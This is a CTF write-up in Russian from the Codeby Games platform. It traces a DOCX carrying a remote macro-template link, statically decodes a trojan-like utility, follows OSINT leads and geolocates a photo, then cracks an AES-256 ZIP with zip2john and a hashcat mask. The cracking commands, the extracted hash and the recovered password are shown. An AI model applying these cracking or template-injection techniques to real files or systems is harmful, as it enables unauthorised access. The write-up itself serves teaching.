# Вложение — Forensic / Stego / OSINT WriteUp

**Платформа:** Codeby Games  
**Категория:** Forensic / Steganography / OSINT / Cracking  
**Сложность:** Сложный  
**Артефакт:** `CV_files.zip` (61 КБ) → `CV.docx`  
**Флаг:** `CODEBY{4sh3s_f4d3_████████████}` — скрыт, лежит в `flag.txt` (31 байт) внутри AES-256 архива `flag.zip`. Слаговое имя флага кодирует всю цепочку: `ashes → fade → sources stay` (утилита **ashmark** → затухающий шаблон → исходники, которые «останутся навсегда» на archive.org).

> Ниже — чистый intended-путь, воспроизводимый с нуля. Оба PoC лежат рядом и проверены end-to-end на реальных артефактах задания.
>
> **Дисклеймер:** всё выполнялось в авторизованной лаборатории Codeby Games. IP `62.173.140.174` — стенд задания; GitHub-аккаунт `c1nderhex`, archive.org-item и e-mail в тексте — синтетические данные задания. Флаг скрыт намеренно. Trojan-утилита `ashmark.exe` анализировалась **статически**, без запуска.

---

## Содержание

1. [Разведка: архив и документ](#1-разведка-архив-и-документ)
2. [Remote Template Injection и сервер](#2-remote-template-injection-и-сервер)
3. [GitHub и trojan-утилита ashmark](#3-github-и-trojan-утилита-ashmark)
4. [Archive.org и зашифрованный флаг](#4-archiveorg-и-зашифрованный-флаг)
5. [Фото и геолокация (OSINT)](#5-фото-и-геолокация-osint)
6. [Взлом архива: zip2john + hashcat GPU mask (PoC)](#6-взлом-архива-zip2john--hashcat-gpu-mask-poc)
7. [Полная цепочка](#7-полная-цепочка)
8. [Тупиковые ветки и особенности](#8-тупиковые-ветки-и-особенности)
9. [Уязвимости и рекомендации](#9-уязвимости-и-рекомендации)
10. [Инструменты и артефакты](#10-инструменты-и-артефакты)

---

## 1. Разведка: архив и документ

`CV_files.zip` — обычный ZIP, внутри единственный файл `CV.docx` (106 КБ). Сам документ — безобидный шаблон рассылки («Newsletter Title», «Type the company name»), видимый текст не несёт ничего полезного. Метаданные (`docProps/app.xml`) выдают шаблон:

~~~xml
<Template>InvoiceTemplate.dotm</Template>
~~~

Разбираем DOCX как ZIP и смотрим связи (relationships):

~~~bash
unzip -o CV_files.zip
unzip -o CV.docx -d docx
cat docx/word/_rels/settings.xml.rels
~~~

~~~xml
<Relationship Id="rId1"
  Type=".../attachedTemplate"
  Target="http://62.173.140.174:21853/InvoiceTemplate.dotm?raw=true"
  TargetMode="External"/>
~~~

Ключевая находка: `word/settings.xml` содержит `<w:attachedTemplate r:id="rId1"/>`, а связь ведёт на **внешний HTTP-URL**. Это **Remote Template Injection** (T1221): при открытии Word подтягивает макрос-шаблон `.dotm` с удалённого сервера. Дата файла `settings.xml.rels` (2026-11-24) отличается от остальных (1980-01-01) — свежая правка.

---

## 2. Remote Template Injection и сервер

Забираем шаблон (только скачивание, не исполнение):

~~~bash
curl -s "http://62.173.140.174:21853/InvoiceTemplate.dotm?raw=true"
~~~

~~~
404 Not Found (nginx)
~~~

Шаблон удалён, но сервер жив. Корень отдаёт блог:

~~~bash
curl -s "http://62.173.140.174:21853/"
~~~

«**NIGHTSHIFT — field notes**», заметки о сетях/протоколах. В подвале подпись:

~~~
maintained by c1nderhex
~~~

Две зацепки:
- ник **`c1nderhex`** — автор;
- суффикс **`?raw=true`** в URL шаблона — характерный для **GitHub raw** (намёк, где искать автора).

Перебор служебных путей сервера даёт ещё один артефакт — «текстовые черновики» из блога:

~~~bash
curl -s "http://62.173.140.174:21853/notes.txt" -o notes.png
file notes.png   # PNG image data, 1488 x 664, RGBA
~~~

`notes.txt` — на самом деле **PNG-панорама** (пригодится в §5).

---

## 3. GitHub и trojan-утилита ashmark

Ищем автора на GitHub:

~~~bash
curl -s "https://api.github.com/users/c1nderhex/repos"
~~~

Единственный репозиторий — **`c1nderhex/ashmark`**, внутри `ashmark.exe`. История коммитов показывает две версии: v1.0.0 (6144 Б) и v1.2.0 (6656 Б) — «Delete ashmark.exe» + повторная загрузка. Скачиваем обе:

~~~bash
curl -sL -o ashmark.exe "https://github.com/c1nderhex/ashmark/raw/main/ashmark.exe"
file ashmark.exe   # PE32+ console x86-64, stripped
~~~

Строки — безобидная SHA-256 утилита (`ashmark 1.2.0`, `SHA-256 file checksum utility`). Но секция `.rodata` новой версии **выросла на 256 байт** относительно v1.0.0. Дизассемблируем `.text` (capstone) и видим ветку `--version`:

~~~asm
; при argv[1] == "--version":
lea  rdx, [rip+...]      ; .rodata+0x20 — скрытый блок
mov  r8d, 0x7b           ; 123 слова
call decode              ; word[i] ^= 0xA5A5  (UTF-16LE)
; затем FNV-1a-подобный хэш по раскодированным словам
cmp  eax, 0xc7eddb17     ; проверка целостности
~~~

То есть по флагу `--version` утилита раскодирует XOR-блок и (при совпадении хэша) печатает сообщение. **Запускать trojan не нужно** — декодируем блок статически. Ключ `0xa5a5`, блок — 123 UTF-16LE слова со смещения `0x20` в `.rodata`.

### PoC декодирования

[`poc_decode_ashmark.py`](poc_decode_ashmark.py) — чистая стандартная библиотека, разбор PE вручную:

~~~bash
python3 poc_decode_ashmark.py ashmark.exe
~~~

Вывод (реальный прогон):

~~~
Исходники залил отдельно - туда, где они будут храниться вечно.
Имя архива оставил прежним: `c1nderhex-ashmark-source.zip`
~~~

«Туда, где будут храниться вечно» — намёк на **Internet Archive (archive.org)**. Имя архива: `c1nderhex-ashmark-source.zip`.

---

## 4. Archive.org и зашифрованный флаг

Ищем item на archive.org:

~~~bash
curl -s "https://archive.org/advancedsearch.php?q=c1nderhex&output=json"
# identifier: c1nderhex-ashmark-source
curl -sL -o source.zip \
  "https://archive.org/download/c1nderhex-ashmark-source/c1nderhex-ashmark-source.zip"
unzip -o source.zip
~~~

Внутри два файла:

~~~
flag.zip   (247 Б, AES-256 Encrypted, внутри flag.txt 31 Б)
1.md       (202 Б)
~~~

`1.md`:

~~~
Пароль для архива геолокация места где мы первый раз увидились,
увидишь фотку и сразу всё поймёшь :)

xx.xxxxx,yy.yyyyy
~~~

Пароль — **геолокация места встречи** в формате `широта,долгота` с 5 знаками после запятой. «Фотка» — панорама `notes.png` с сервера (§2).

---

## 5. Фото и геолокация (OSINT)

`image1.jpeg`/`image2.jpeg` внутри DOCX — **шум-пустышка** (128×128, значения 176–227, гладкая гистограмма, автокорреляция как у шума Перлина; LSB/битовые плоскости/спектр Фурье — пусто). Настоящее фото — `notes.png` (1488×664) с сервера: синее небо + земляные/деревянные стены реконструкции.

Обратный поиск по изображению (Yandex Smart Camera) и сопоставление с галереей музея дают место: **поселение Ботай** (ботайская культура), село **Никольское, Айыртауский район, Северо-Казахстанская область**. Источник — статья музея:

~~~
https://botaimuseum.kz/novosti/1040-priezd-akima-severo-kazakhstanskoj-oblasti
«...поселении Ботай (Айыртауский район село Никольское)...»
~~~

Координаты поселения — в районе `53.2xxxxx, 67.6xxxxx` (не село Ботай `53.30/67.64` и не сам Никольское `53.23/67.52`, а именно археологическая площадка). Точное значение подбираем в §6.

---

## 6. Взлом архива: zip2john + hashcat GPU mask (PoC)

`flag.zip` — WinZip **AES-256** (`Method = AES-256 Deflate`). Пространство паролей: широта `53.2abcd`, долгота `67.6efgh` → `10^4 × 10^4 = 10^8`. На CPU (john/pyzipper ~150–1000 kH/s) это минуты-часы; на **GPU hashcat** — секунды.

### Снятие хэша

~~~bash
zip2john.exe flag.zip > flag.hash
~~~

~~~
flag.zip:$zip2$*0*3*0*896e506d21bfbbf3b1e74aa1b8c91894*976d*1f*226090bec2550e0b5fe0029c07fc032d4e8d28c4c1f0e3249666620d2b167b*186fe6894db633b91ba7*$/zip2$:::::flag.zip-flag.txt
~~~

Для hashcat нужен **чистый** `$zip2$...$/zip2$` без префикса `flag.zip:` и хвоста `:::::`.

### GPU-маска

hashcat mode **13600** (WinZip), атака по маске `-a 3`, оптимизированные ядра `-O`. Запускать **из директории hashcat** (иначе не найдёт `./OpenCL/`), хэш класть в **ASCII-путь** (кириллица в пути ломает загрузку):

~~~bash
cd "C:\!KTM\ProgramKTM\!hashcat-6.2.6"
hashcat.exe -m 13600 -a 3 -O flag_hc.hash "53.2?d?d?d?d,67.6?d?d?d?d"
~~~

Вывод (реальный прогон, RTX 4060 Laptop):

~~~
Speed.#*.........: 2573.1 kH/s
Status...........: Cracked
Recovered........: 1/1 (100.00%) Digests
$zip2$*0*3*0*896e...186fe6894db633b91ba7*$/zip2$:53.20013,67.65510
~~~

**Пароль: `53.20013,67.65510`.**

### PoC взлома

[`poc_crack_flagzip.py`](poc_crack_flagzip.py) — снимает хэш (встроенный экстрактор `$zip2$`, эквивалент zip2john, либо внешний `zip2john.exe`), гоняет hashcat-маску и извлекает флаг:

~~~bash
python3 poc_crack_flagzip.py flag.zip \
  --hashcat "C:/!KTM/ProgramKTM/!hashcat-6.2.6/hashcat.exe"
~~~

Вывод (реальный прогон):

~~~
[*] hash: $zip2$*0*3*0*896e506d21bfbbf3b1e74aa1b8c91894*976d*1f*2260...*186f...*$/zip2$
[+] PASSWORD: 53.20013,67.65510
[+] FLAG: CODEBY{4sh3s_f4d3_████████████}   ← флаг скрыт
~~~

---

## 7. Полная цепочка

~~~
CV_files.zip → CV.docx
   │  word/_rels/settings.xml.rels: attachedTemplate → внешний URL
   ▼
http://62.173.140.174:21853/InvoiceTemplate.dotm?raw=true  (404)
   │  корень: блог NIGHTSHIFT, подпись c1nderhex, ?raw=true → GitHub
   │  /notes.txt → PNG-панорама поселения
   ▼
github.com/c1nderhex/ashmark → ashmark.exe v1.2.0
   │  .rodata +0x20: 123 слова XOR 0xA5A5 (ветка --version)
   ▼
«Исходники... храниться вечно... c1nderhex-ashmark-source.zip»
   ▼
archive.org/item/c1nderhex-ashmark-source → source.zip
   │  1.md: пароль = геолокация, формат xx.xxxxx,yy.yyyyy
   │  flag.zip: AES-256, flag.txt
   ▼
фото → поселение Ботай (с. Никольское, Айыртауский р-н)
   │  координаты 53.2xxxxx, 67.6xxxxx
   ▼
zip2john → hashcat -m 13600 -a 3 mask "53.2?d?d?d?d,67.6?d?d?d?d"
   ▼
пароль 53.20013,67.65510 → flag.txt → CODEBY{...}
~~~
